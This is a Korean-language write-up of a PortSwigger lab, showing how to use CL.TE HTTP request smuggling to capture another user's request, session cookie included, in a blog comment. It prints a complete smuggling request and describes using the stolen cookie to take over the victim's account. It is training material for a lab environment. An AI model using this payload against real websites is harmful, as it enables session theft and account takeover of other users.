# HTTP 요청 스머글링으로 다른 사용자의 요청 가로채기

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/exploiting/lab-capture-other-users-requests)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

다른 사용자의 요청을 가로챈다.

## 풀이

CL.TE 밀반입으로 피해자의 다음 요청(쿠키 포함)을 댓글 본문에 캡처시킨다.

1. 블로그 글에 댓글을 달고, 댓글 작성 요청에서 `comment` 파라미터가 **맨 마지막**에 오도록 본문 순서를 바꿔 여전히 동작하는지 확인.
2. 밀반입 프리픽스로 댓글 작성 요청을 보내되 `Content-Length`를 크게(예: 400) 잡아 뒤따르는 피해자 요청이 `comment` 값으로 들어오게 한다:

```
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 256
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 400
Cookie: session=your-session-token

csrf=your-csrf-token&postId=5&name=Carlos&email=carlos%40x.net&website=&comment=test
```

3. 글을 보면 피해자 요청(쿠키 헤더 포함)이 댓글로 올라온다. 타임아웃이 나면 `Content-Length`를 줄인다.
4. 그 Cookie로 피해자 계정에 접근한다.

## 포인트

- 밀반입 프리픽스의 큰 Content-Length가 뒤 사용자의 요청을 삼켜 댓글로 저장 → 세션 쿠키 탈취.
